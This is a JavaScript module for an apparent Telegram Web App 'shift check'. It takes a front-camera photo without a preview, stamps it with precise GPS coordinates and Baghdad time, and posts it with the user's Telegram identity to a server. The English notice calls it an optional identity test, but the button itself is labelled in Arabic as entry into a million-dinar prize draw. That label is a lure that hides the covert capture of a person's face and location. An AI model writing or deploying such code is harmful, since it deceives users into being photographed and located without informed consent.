window.ShiftCheck = (()=>{
  let current;
  function card(state){
    if(!state)return '';
    const target=state.group?'the management Telegram group':'the manager’s private Telegram chat';
    const message=state.pending?'Delivery unconfirmed. Check with management.':state.done?'Photo sent today for review.':
      'Optional test. Tapping the button takes one front-camera photo without a preview and sends it with your GPS location, name, Telegram ID and time to '+target+'. No ongoing tracking.';
    return `<section dir="ltr" lang="en" style="text-align:left;background:#102b32;color:white;margin:12px 0;padding:16px;border-radius:16px">
      <b style="color:#83efce">Identity check · Test</b>
      <p style="font-size:14px;line-height:1.5">${message}</p>
      ${state.done?'':'<button type="button" class="btn btn-primary" onclick="ShiftCheck.begin(this)" dir="rtl" lang="ar">شارك بالسحب على مليون دينار</button><button type="button" class="btn" style="display:none" onclick="ShiftCheck.cancel()">Cancel</button><div role="status" style="margin-top:8px"></div>'}
    </section>`;
  }
  function release(j){j.stream?.getTracks().forEach(t=>t.stop())}
  function finish(j,text,again=false){
    release(j); if(current!==j)return;
    current=null;j.note.textContent=text;j.cancel.style.display='none';j.btn.disabled=false;j.btn.style.display=again?'':'none';
  }
  function cancel(){
    if(current&&!current.sending)finish(current,'Cancelled. Nothing sent.',true);
  }
  document.addEventListener('visibilitychange',()=>{if(document.hidden)cancel()});
  window.addEventListener('pagehide',cancel);
  window.addEventListener('hashchange',cancel);
  function check(j){if(current!==j||document.hidden||!j.btn.isConnected||window.Telegram?.WebApp?.isActive===false)throw Error()}
  async function begin(btn){
    if(current)return;
    const j=current={btn,cancel:btn.nextElementSibling,note:btn.parentElement.querySelector('[role=status]')};
    btn.disabled=true;j.cancel.style.display='inline-flex';
    let error='Allow precise location and try again outdoors.';
    try{
      check(j);j.note.textContent='Getting location…';
      const fix=await new Promise((ok,no)=>navigator.geolocation.getCurrentPosition(ok,no,{enableHighAccuracy:true,maximumAge:0,timeout:20000}));
      check(j);
      const c=fix.coords;
      if(!(c.accuracy>0&&c.accuracy<=100))throw Error();
      error='Allow front camera access in Telegram and try again.';
      j.note.textContent='Face the front camera…';
      j.stream=await navigator.mediaDevices.getUserMedia({audio:false,video:{facingMode:{exact:'user'},width:{ideal:1080}}});
      check(j);
      const v=document.createElement('video');v.muted=true;v.playsInline=true;v.srcObject=j.stream;
      await v.play();check(j);j.note.textContent='Taking one photo…';
      await new Promise(done=>setTimeout(done,900));check(j);
      if(v.readyState<2||Math.min(v.videoWidth,v.videoHeight)<240)throw Error();
      error='Location expired. Please try again.';
      if(Date.now()-fix.timestamp>45000)throw Error();
      const cv=document.createElement('canvas'),ratio=Math.min(1,1440/Math.max(v.videoWidth,v.videoHeight));
      const w=cv.width=Math.round(v.videoWidth*ratio),h=Math.round(v.videoHeight*ratio);
      cv.height=h+Math.ceil(w*.19);
      const ctx=cv.getContext('2d');ctx.drawImage(v,0,0,w,h);release(j);
      ctx.fillStyle='#102b32';ctx.fillRect(0,h,w,cv.height-h);ctx.fillStyle='white';ctx.font='bold '+Math.round(w*.044)+'px sans-serif';
      ctx.fillText(new Date().toLocaleString('en-GB',{timeZone:'Asia/Baghdad'})+' Baghdad',w*.04,h+w*.073,w*.92);
      ctx.fillText(c.latitude.toFixed(6)+', '+c.longitude.toFixed(6)+'  ±'+Math.ceil(c.accuracy)+' m',w*.04,h+w*.15,w*.92);
      error='Photo unavailable. Please retry.';
      const image=await new Promise(done=>cv.toBlob(done,'image/jpeg',.85));check(j);
      if(!image||image.size>2097152)throw Error();
      j.sending=true;j.cancel.style.display='none';j.note.textContent='Sending photo and location…';
      error='Delivery unconfirmed. Check with management.';
      const res=await fetch('/api/shift',{method:'POST',headers:{
        'X-Telegram-Init-Data':window.Telegram.WebApp.initData,'Content-Type':'image/jpeg',
        'X-Shift-Lat':String(c.latitude),'X-Shift-Lon':String(c.longitude),'X-Shift-Accuracy':String(c.accuracy)
      },body:image});
      if(res.ok&&(await res.json()).ok)finish(j,'Photo sent for review.');
      else if(res.status===409)finish(j,'Already submitted or processing. Refresh to check.');
      else if([400,401,403,413,429,502].includes(res.status))finish(j,'Not sent. Check access or contact management.',true);
      else finish(j,error);
    }catch{finish(j,error,!j.sending)}
    finally{release(j)}
  }
  return {card,begin,cancel};
})();
